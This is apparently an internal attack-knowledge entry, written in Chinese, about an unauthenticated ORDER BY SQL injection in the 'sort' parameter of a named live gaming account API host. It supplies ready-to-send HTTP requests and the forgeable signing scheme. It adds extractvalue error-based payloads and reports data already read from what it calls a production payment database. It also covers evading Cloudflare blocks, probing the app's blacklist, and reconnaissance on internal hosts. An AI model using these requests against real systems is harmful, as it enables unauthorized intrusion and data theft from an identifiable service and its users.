# in101 账号 API 网关 POST /api/agent/teamDetailDay sort 未授权 ORDER BY 注入

> 技术面与 `nb9game-cc-account-api-teamdetailday-sort-order-by-sqli`（kb 590）完全同源：
> 同一个 cc-account-api 代码库、同一个无密钥 md5 签名口径、同一个 `sort` 拼接点。
> 本条只记**本实例（in101 品牌新暴露网关）的差异面**：部署形态、路径前缀、后端库归属、读数结果。

## 0. 一句话

`POST /api/agent/teamDetailDay` 的 body 参数 `sort` 被原样拼进 `ORDER BY`，
**零凭据**（query sign=md5("")、body sign=md5("AUTO,uid,search")）即可：
基线 200/53B → `sort=desc'` 500/7634B PDOException 1064 →
`extractvalue` 报错通道只读读出 MySQL 8.0.44、`database()=p8_cc-pay-center`、10 个 schema。

## 1. 前置条件

- 目标 `https://acc-o3bapnq98z.in101game.net` 可达；Cloudflare 前置，**不经 AWS ALB**。
- 本机实测出口可直连（`curl.exe --noproxy "*"` / Python `urllib`、`trust_env=False` 均可），
  未使用 socks 也能过 CF；若本机 NAT 出口被 CF 拦（403 / 17B `error code: 1006`），换干净出口或 socks5h 代理。
- **无需**账号 / 会话 / Cookie / Token / Authorization。
- `uid` 无需真实存在：注入发生在 ORDER BY 解析期，返回空 list 不影响判定。
- 串行 ≥3.2s/发，报错页 7KB+，不要并发轰炸。

## 2. 部署形态与路径前缀判定（本实例关键）

先花两发确定前缀，cc-account-api 同族存在「根级 `/agent/*`」与「`/api/agent/*`」两种形态：

```
GET https://<HOST>/            → 404 / 548B  nginx（根路径未反代）
GET https://<HOST>/api/system/getInfo → 200 / 31B  {"code":100,"msg":"","data":{}}
```

判读：根 404 + `/api/*` 有 cc-account-api 形态响应 ⇒ **走 `/api` 前缀**（本实例是这种）。
如果根直接回业务 JSON，则改用根级 `/agent/teamDetailDay`（同族另一形态）。

## 3. 签名口径（无密钥，可离线复算）

```
query: ?sign = md5("")                        = d41d8cd98f00b204e9800998ecf8427e   # 中间件不校验
body : sign = md5(f"{ms},{uid},{search}")     # 字段顺序固定 ms,uid,search
```

例：`md5("AUTO,64099670,0") = 97b124c04a83cfde5404e85c185bafdc`
**`sort` 不在签名覆盖范围** —— 改 sort 不用重签，这是能直接改现成请求打的关键。
`sign` 写错顺序（如 uid,ms）会 400 sign err。

## 4. 基线（必做，证明不是"随手就 500"）

```http
POST /api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc-o3bapnq98z.in101game.net
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望：`HTTP 200`，53B：

```json
{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}
```

## 5. 注入判定（只改 sort，其余含 sign 全不动）

```http
POST /api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc-o3bapnq98z.in101game.net
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc%27&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

（`%27` 即单引号 `'`；form 编码下未编码的 `'` 也可。）

期望：`HTTP 500`，约 7634B：

```
PDOException: SQLSTATE[42000]: Syntax error or access violation: 1064 ...
in /cc-account-api/vendor/illuminate/database/Connection.php:423
```

硬证据是回显 SQL 里出现 `order by ... desc'`（引号确实进了 SQL），比"看到 500"可靠。

## 6. 报错注入读数（extractvalue / 1105 通道）

```http
sort=desc,extractvalue(1,concat(0x7e,version()))
sort=desc,extractvalue(1,concat(0x7e,database()))
sort=desc,extractvalue(1,concat(0x7e,(SELECT COUNT(*) FROM information_schema.schemata)))
```

本实例实测回显：

```
'~8.0.44'                 # MySQL 8.0.44
'~p8_cc-pay-center'       # 当前库 = p8 生产租户库
'~10'                     # information_schema.schemata 共 10 个 schema
```

- 第一个参数必须常量；第二个参数用 `concat(0x7e, <expr>)`，`~` 作截取标记。
- 单次回显长度受 XPATH 报错限制，长内容用 `substr(<expr>,1,30)` / 偏移分段读。
- `extractvalue` 报错通道为**只读**，不要写/DDL/DML/INTO OUTFILE、不要堆叠语句。

## 7. 判据 / 证伪

- 成立：基线 200/53B，且仅改 sort 为 `desc'` → 500 + 1064 + 回显拼入的 `desc'`。
- 读数成立：`version()` → `~8.0.44`，`database()` → `~p8_cc-pay-center`，可重复。
- 不成立（任一即放弃本点）：`sort=desc'` 仍返回 200 正常 list；extractvalue 无 XPATH 回显；
  `database()` 不是 `p8_cc-pay-center`（说明打到了别的租户/别的库）。
- 误报排除：换一个不存在的列名（如 `sort=NoSuchCol9`）若与基线逐字节同形 ⇒ 参数未进 SQL。

## 8. 常见失败原因

- **400 sign err**：body 缺 sign 或顺序错（必须 `ms,uid,search`）；query 侧固定 md5("")。
- **200 空 list 就以为打不动**：先按 §5 加单引号。若仍 200，是应用层黑名单静默回落（见 §9），不是"无注入"。
- **403 / 17B error code: 1006**：CF 拦出口，换干净出口/socks5h；本实例普通直连即可，先试直连。
- **500 但无 SQL 回显**：目标 debug 关闭时只回通用错误页，可退化为布尔/时间盲注或换目标。
- **路径 404**：前缀判错，按 §2 在 `/api/agent/...` 与 `/agent/...` 间切换。

## 9. 边界：应用层黑名单（本实例实测）

| 载荷 | 结果 |
|---|---|
| `desc,extractvalue(1,concat(0x7e,(SELECT @@hostname)))` | **200 / 53B**（被静默回落，未取到 hostname） |

判读纪律：**200 空 list ≠ 无注入**。子串含 `@@`、`user(`、`load_file(` 等常被应用层过滤成正常排序；
先确认 `desc'` 能 500+1064，再逐个子串试边界。

## 10. 资产归属（本次新增情报）

- 该网关与既有 `cc-account-api` 是**同一份代码**，但属于 in101 品牌新暴露入口：
  主机名从公开前端 JS 包（`/assets/index-2mQwOXme.js`）静态提取得到。
- 后端库 `p8_cc-pay-center` 指向已登记的 **p8 生产租户库（ip-172-30-1-143）**，
  本条是该实例的**第 2 条入口**，不是新 RDS 实例。
- 仅读到 10 个 schema 计数；如需库内表/列，继续用 `information_schema` 只读枚举。